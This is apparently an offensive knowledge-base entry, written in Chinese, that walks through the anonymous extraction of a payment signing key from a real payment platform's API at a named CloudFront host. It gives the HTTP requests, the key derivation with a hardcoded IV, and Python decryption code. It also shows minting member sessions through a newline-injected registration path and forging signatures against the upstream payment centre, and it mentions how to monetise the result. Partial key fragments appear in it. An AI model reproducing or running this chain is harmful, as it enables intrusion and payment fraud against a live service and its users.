# payTypeSetting 匿名下发平台支付签名 signKey（siteCode=1863）

## 定位与增量

本平台已有条目覆盖 `payTypeV4` / `payCategoryChannelList` / `NOPayList` 的匿名 signKey 泄露
（KB `sitecode3316-hall-finance-paytypev4-signkey-unauth`、`wg-lobby-hall-nopaylist-unauth-signkey-leak`）。
本条记录的是**另一个此前未登记的匿名泄露点 `GET /hall/api/finance/pay/payTypeSetting`**，
并在 siteCode=1863 上确认为**与 fc361cdb 集群不同的另一把 signKey**（分集群密钥），
同时给出「上游不强制校验 sign」这一已证否边界，避免后续重复投入。

## 前置条件

1. `/hall/api` 可达（本例 CloudFront 落地域 `d23b589l4be0kc.cloudfront.net`，直连；入口前端 ELB:12478）。
2. 头 `siteCode: 1863`、`currency: CNY`、`x-version: 9`。
3. 本机有系统代理时必须让代理失效：`requests.Session().trust_env = False` / `curl --noproxy '*'`，
   否则代理页会造出假 200（这类目标最常见的误判源）。
4. 无需账号、Cookie、设备态。

## 1) 匿名取 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: d23b589l4be0kc.cloudfront.net
siteCode: 1863
currency: CNY
x-version: 9
platformType: 5
language: zh-CN
```

```json
200 {"code":1,"msg":"返回成功","data":{"token":"<staticToken>","site_status":0}}
```

## 2) 信封参数

```
k1 = md5(token + md5hex(token))[2:18]     # 16 位 hex = 16 字节
IV = 5421698523412578
AES-128-CBC + ZeroPadding，响应体 base64
```

Python 解密：

```python
import base64, hashlib
from Crypto.Cipher import AES

def dec(body: str, token: str) -> str:
    k1 = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]
    c = AES.new(k1.encode(), AES.MODE_CBC, b"5421698523412578")
    return c.decrypt(base64.b64decode(body)).rstrip(b"\x00").decode()
```

## 3) 核心：匿名读 payTypeSetting

```http
GET /hall/api/finance/pay/payTypeSetting HTTP/1.1
Host: d23b589l4be0kc.cloudfront.net
siteCode: 1863
currency: CNY
token: <staticToken>
```

→ `200`，约 `5440B` base64 密文。k1 解密后结构：

```json
{"code":1,
 "msg":"返回成功",
 "data":{
   "payTypeList":[ /* 20 条跨币种 payType 表 */ ],
   "signKey":"<REDACTED>"      // 平台级支付签名密钥（32 位，本靶标实测前缀 11asdf / 后缀 12132）
 }}
```

**判据**：完全没有账号/登录态，只带公开 staticToken 就拿到 `data.signKey`，即成立。

## 4) 交叉验证：会员侧接口复读同一密钥

会员会话可由 `/hall/api/member/register%0a` 零验证码现铸（uid 例：272622408）。
**会话信封键与匿名不同**：`k2 = md5(session_key + uid)[:16]`，IV 仍为 `5421698523412578`。

```http
POST /hall/api/finance/pay/payCategoryChannelList HTTP/1.1
Host: d23b589l4be0kc.cloudfront.net
siteCode: 1863
currency: CNY
token: <session_key>
x-object-id: {"uid":"<uid>"}
Content-Type: text/plain

<base64(AES-128-CBC(k2, IV, zeroPad("{}")))>
```

```json
200 / 280B 解密 →
{"code":1,"data":{"signKey":"<与 payTypeSetting 同值>",
                  "channelAllocDimension":1,"realInfoRule":1,
                  "onlineOrderEffectiveTime":1800}}
```

```http
POST /hall/api/finance/pay/NOPayList HTTP/1.1
Host: d23b589l4be0kc.cloudfront.net
siteCode: 1863
currency: CNY
token: <session_key>
x-object-id: {"uid":"<uid>"}
Content-Type: text/plain

<k2 密文 "{}">
```

→ `200 / 4332B` **明文**，含同一 `signKey`、`merchAgentId=41329`、`merchCode="walletpay"`、
`"url":"https://d23b589l4be0kc.cloudfront.net/pay/paysubmit/1863"`。

两个独立接口复读同一 `signKey` → 证明它是服务端平台支付签名密钥，不是前端随机值。

## 5) 该密钥的用途（前端 bundle 还原）

`js_optimized-chunk-member-interaction.CR4uLzet.js`：

```js
Wg = ({payload, signKey, ...}) =>
  md5(按键名升序拼 "k=v" 用 "&" 连接 + "&key=" + signKey)
```

- 直连上游 `walletpay/paycenter` 时 body 带 `sign = Wg(params, signKey)`；
- `/hall/api/finance/pay/wallet/no/buy` 另以请求头 `Sign-key` 传 `signKey` 末 4 位（本例 `2132`）。

## 6) 影响边界（已实测，必须记录）

用该 signKey 按上面算法对上游 walletpay/paycenter 构造签名后实测：**错误或缺失 `sign` 同样返回
`code=1`，上游并未强制校验签名**。因此：

- 成立的是「平台级支付签名密钥 + 全量 payType 表明文外泄」；
- 不能据此证明可篡改金额（无金额篡改回显）；
- 要变现仍需真实商户成员映射（`merchantMemberNo`/`merchantId`）或其它写侧入口。

## 常见误判 / 失败原因

| 现象 | 含义 | 处理 |
|---|---|---|
| `410099 设备已登出` | currency 头不是该租户启用币种 | 1863 用 `CNY`；换错币种会直接拒 |
| 返回 HTML / SPA 外壳 | 命中了系统代理页或 nginx 兜底 | `--noproxy '*'` / `trust_env=False`，核对 Host |
| 解密乱码 | token 取错或填充不对 | 用本次 getSysInfo 的 token 重算 k1；ZeroPadding 与 PKCS7 都试 |
| `404` | 打到了纯静态前端域 | 从 `/cocos/config_data.json`（AES-128-ECB `thanks,pig4cloud`）解出 api_domain 再打 |
| `payCategoryChannelList` 回 41050 | 用了 k1 或错 uid | 会话路由必须 `k2 = md5(session_key+uid)[:16]` |

## 关联

- 同族匿名 signKey 泄露：`sitecode3316-hall-finance-paytypev4-signkey-unauth`（payTypeV4/payTypeV5/payCategoryChannelList/payListV5，多租户 fc361cdb 集群）
- 同 task 的 NOPayList 版：`wg-lobby-hall-nopaylist-unauth-signkey-leak`（siteCode=1579）
- 签名伪造链与集群差异：`wg-lobby-cross-tenant-pback-1002-vs-318005-signkey-clusters`